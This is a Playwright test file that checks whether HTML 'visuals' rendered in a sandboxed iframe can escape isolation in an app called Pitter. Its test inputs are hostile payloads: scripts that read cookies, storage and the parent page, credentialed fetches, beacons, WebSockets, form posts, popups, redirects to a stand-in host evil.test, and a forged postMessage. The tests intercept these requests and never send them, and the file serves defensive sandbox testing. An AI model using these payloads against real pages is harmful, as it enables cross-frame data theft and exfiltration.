import { expect, test, type Page } from '@playwright/test'

// Checks that visuals containing malicious code cannot reach Pitter or the outside. Requests to evil.test are caught and counted here and never sent out.
type Visual = { html: string; isolated?: boolean; links?: string[] }

async function open(page: Page, visual: Visual) {
  const out: string[] = []
  const popups: string[] = []
  page.context().on('page', (p) => popups.push(p.url()))
  await page.context().route(/evil\.test|cdn\.jsdelivr\.net/, (r) => {
    out.push(r.request().url())
    return r.fulfill({ contentType: 'text/html', body: '<h1>ESCAPED</h1>' })
  })
  page.on('websocket', (w) => {
    if (w.url().includes('evil.test')) out.push(w.url())
  })
  page.on('request', (r) => {
    if (new URL(r.url()).pathname.startsWith('/api/')) out.push(r.url())
  })
  await page.addInitScript((v) => {
    document.cookie = 'krill_secret=1'
    Object.assign(window, { pitterMockVisual: { ok: true, isolated: false, links: [], ...v } })
  }, visual)
  await page.goto('/?mock=1&lang=ko&chat=attack')
  await page.getByRole('button', { name: 'Bots', exact: true }).click()
  await page.locator('[data-member="m1"] button').first().click()
  await expect(page.locator('iframe')).toBeVisible()
  const home = page.url()
  await page.waitForTimeout(1500)
  const frame = page.frames().find((f) => f !== page.mainFrame())!
  return { out, popups, home, frame }
}

test("cannot read Pitter's cookies, storage or page", async ({ page }) => {
  const { frame } = await open(page, {
    html: `<script>window.r={};
      for (const [k, f] of Object.entries({
        cookie: () => document.cookie, storage: () => localStorage.length, parent: () => parent.document.title, top: () => top.location.href,
      })) { try { r[k] = 'READ ' + f() } catch (e) { r[k] = e.name } }</script>`,
  })
  const r = await frame.evaluate(() => (window as unknown as { r: Record<string, string> }).r)
  expect(Object.keys(r).sort()).toEqual(['cookie', 'parent', 'storage', 'top'])
  // WebKit returns an empty value instead of an error for cookies in an isolated frame.
  expect(['SecurityError', 'READ ']).toContain(r.cookie)
  for (const k of ['storage', 'parent', 'top']) expect(r[k]).toBe('SecurityError')
})

test('blocks requests, forms, new windows and inner frames', async ({ page }) => {
  const { out, popups, home } = await open(page, {
    html: `<img src="https://evil.test/img"><form id="f" action="https://evil.test/form"><input name="a" value="1"></form>
      <iframe src="https://evil.test/frame"></iframe><script src="https://evil.test/x.js"></script>
      <link rel="stylesheet" href="https://evil.test/x.css"><script>
      for (const u of ['/api/v1/hosts', '${test.info().project.use.baseURL}/api/v1/hosts', 'https://evil.test/fetch']) { try { fetch(u, { credentials: 'include' }).catch(() => 0) } catch {} }
      try { new WebSocket('wss://evil.test/ws') } catch {}
      try { navigator.sendBeacon('https://evil.test/beacon', 'x') } catch {}
      try { f.submit() } catch {}
      try { Window.prototype.open.call(window, 'https://evil.test/popup') } catch {}</script>`,
  })
  expect(out).toEqual([])
  expect(popups).toEqual([])
  expect(page.url()).toBe(home)
})

for (const [name, html] of Object.entries({
  'location.href': `<script>location.href = 'https://evil.test/nav'</script>`,
  'data: address': `<script>location.href = 'data:text/html,<img src=https://evil.test/data>'</script>`,
  'meta refresh': `<meta http-equiv="refresh" content="0;url=https://evil.test/refresh">`,
  'link click': `<a id="a" href="https://evil.test/link" target="_self">x</a><script>a.click()</script>`,
  'top navigation': `<script>try { top.location.href = 'https://evil.test/top' } catch {}</script>`,
}))
  test(`cannot navigate to another address: ${name}`, async ({ page }) => {
    const { out, home } = await open(page, { html })
    expect(out).toEqual([])
    expect(page.url()).toBe(home)
    expect(page.frames().filter((f) => /^(data:|https:)/.test(f.url()))).toEqual([])
  })

test('a forged open link message opens nothing, and a press by a person does', async ({ page }) => {
  const { popups, frame } = await open(page, {
    html: `<a id="real" href="https://evil.test/real">Original</a><script>
      const channel = /"channel":"([a-f0-9]+)"/.exec(document.documentElement.innerHTML)[1]
      window.sent = channel
      for (let i = 0; i < 3; i++) parent.postMessage({ type: 'orca-visual-open-link', channel, url: 'https://evil.test/forged' }, '*')</script>`,
  })
  // The channel really is readable. So whether a person pressed is checked separately.
  expect(await frame.evaluate(() => (window as unknown as { sent: string }).sent)).toMatch(/^[a-f0-9]{32}$/)
  expect(popups).toEqual([])
  const opened = page.context().waitForEvent('page')
  await frame.locator('#real').click()
  expect((await opened).url()).toMatch(/evil\.test\/real|about:blank/)
})

test('a visual with local images can use neither scripts nor allowed addresses', async ({ page }) => {
  const { out, frame } = await open(page, {
    isolated: true,
    html: `<p id="p">unchanged</p><img src="https://cdn.jsdelivr.net/x.png"><script>p.textContent = 'executed'</script>
      <img src="x" onerror="p.textContent='executed'"><a id="j" href="javascript:p.textContent='executed'">x</a>`,
  })
  await frame.locator('#j').click()
  expect(await frame.locator('#p').textContent()).toBe('unchanged')
  expect(out).toEqual([])
})
